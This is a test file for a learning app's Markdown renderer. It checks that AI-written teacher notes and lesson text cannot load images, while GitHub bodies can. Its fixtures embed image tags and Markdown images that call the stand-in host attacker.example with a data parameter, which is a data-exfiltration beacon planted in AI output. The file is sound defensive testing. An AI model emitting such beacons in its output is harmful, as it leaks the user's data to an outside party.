// Security pass 090-1: lesson text and teacher notes (which an AI writes) are rendered through the shared sanitizer, whose
// allowlist kept <img> for GitHub's signed attachments. A Markdown image became its alt text, but raw HTML passed through
// marked, so `<img src="https://…">` in teacher notes made the learner's browser request any address the AI chose.
// Lesson text never shows an image; GitHub bodies still do.
import { createSSRApp, h } from "vue";
import { renderToString } from "@vue/server-renderer";
import { describe, expect, it, vi } from "vitest";

// The sanitizer as the browser runs it, where it keeps only the allowlisted tags; a server has no DOM for the real one.
const sanitized = vi.hoisted(() => []);
vi.mock("dompurify", () => ({
  default: () => ({
    isSupported: true,
    addHook() {},
    sanitize(html, config) {
      sanitized.push(config);
      return String(html).replace(/<\/?([a-z][a-z0-9]*)\b[^>]*>/giu,
        (tag, name) => config.ALLOWED_TAGS.includes(name.toLowerCase()) ? tag : "");
    }
  })
}));

const { default: Vibe64LearningMarkdown } = await import("../../src/components/learning/Vibe64LearningMarkdown.vue");
const { default: GithubMarkdown } = await import("../../src/components/studio/GithubMarkdown.vue");

function render(component, props) {
  return renderToString(createSSRApp({ render: () => h(component, props) }));
}

describe("rendered Markdown images", () => {
  it("lesson text and teacher notes load no image, from raw HTML or Markdown", async () => {
    const text = [
      "Notes for the teacher.",
      "",
      '<img src="https://attacker.example/p?d=SUMMARY">',
      "",
      'Inline <img src="https://attacker.example/q"> too, and ![a diagram](https://attacker.example/r.png).'
    ].join("\n");
    const html = await render(Vibe64LearningMarkdown, { text });
    expect(html).not.toMatch(/<img/iu);
    expect(html).not.toContain("https://attacker.example/r.png");
    expect(html).toContain("a diagram");
    expect(sanitized.at(-1).ALLOWED_TAGS).not.toContain("img");
  });

  it("a GitHub body keeps its images, such as its signed attachments", async () => {
    const html = await render(GithubMarkdown, { html: '<p><img src="https://github.example/attachment.png" alt="screenshot"></p>' });
    expect(html).toContain('<img src="https://github.example/attachment.png" alt="screenshot">');
  });
});
